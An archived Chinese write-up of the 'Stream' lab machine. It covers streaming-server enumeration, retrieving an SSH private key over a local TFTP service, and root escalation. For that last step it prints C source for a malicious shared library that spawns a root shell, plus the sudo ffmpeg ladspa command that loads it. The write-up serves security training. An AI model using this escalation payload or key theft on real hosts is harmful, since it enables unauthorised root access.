---
title: 靶机Stream
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2026/03/15/%E9%9D%B6%E6%9C%BAStream
published_at: '2026-03-15'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 目录爆破基本上没得到啥信息 80没得到什么有效信息看看其它的，流媒体服务器。 流媒体服务器（Media Streaming Server） 是一种专门用来 传输音视频流 的服务器。 这里的8888和8889都是支持网页去看视频的，然后另外两个端口分别是通过rtmp和rtsp。所以我们去枚举一下接口发现/live有个视频...
license: 版权归原作者所有
content_hash: sha256:c9e5db46814bda0acaaddbf382fa17d5ea9a784eeb6c1c07e169c130ba7344c0
---

> **原文标题**：靶机Stream
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2026/03/15/%E9%9D%B6%E6%9C%BAStream>
> **发布日期**：2026-03-15 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## userflag

![image-20260315194546800](./images/01.webp)

目录爆破基本上没得到啥信息

![image-20260315194912819](./images/02.webp)

80没得到什么有效信息看看其它的，流媒体服务器。

**流媒体服务器（Media Streaming Server）** 是一种专门用来 **传输音视频流** 的服务器。

这里的8888和8889都是支持网页去看视频的，然后另外两个端口分别是通过rtmp和rtsp。所以我们去枚举一下接口发现/live有个视频

```tex
http://192.168.3.13:8888/live
http://192.168.3.13:8889/live
ffplay rtmp://10.27.220.191:1935/live
ffplay rtsp://192.168.3.13:8554/live
```

四种方式都可以拿到视频

![image-20260315200152921](./images/03.webp)

拿去ssh试试，发现ok，那么就直接读userflag即可

## rootflag

接着就是提权

![image-20260315200437071](./images/04.webp)

UDP 69 是TFTP的默认端口

**TFTP 服务**是一个非常简单的文件传输服务。sudo和suid都没有，看看进程`ps aux`

![image-20260315201400861](./images/05.webp)

root以treadin的身份去启动tftp，去连接一下本地的tftp(启动命令里不加 `-s`，TFTP 服务的「根目录」会变成**运行用户的家目录**)

连上之后我们尝试去看看treadin有没有ssh的密钥

![image-20260315203026510](./images/06.webp)

get到公钥认证文件，同时我们也知道了是要的文件名id_ed25519，get到复制到kali

![image-20260315203252774](./images/07.webp)

![image-20260315203336838](./images/08.webp)

咋和前面那个靶机提权思路类似哈哈，靶机貌似没有gcc，不过没关系，我们到kali上用就行

```sh
cat << EOF > /tmp/shell.c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

gcc -shared -fPIC /tmp/shell.c -o /tmp/shell.so

scp -i test shell.so treadin@target:/tmp/
```

回到靶机

```sh
sudo ffmpeg -f lavfi -i anullsrc -af "ladspa=file=/tmp/shell.so" -f null -
```

![image-20260315204242936](./images/09.webp)
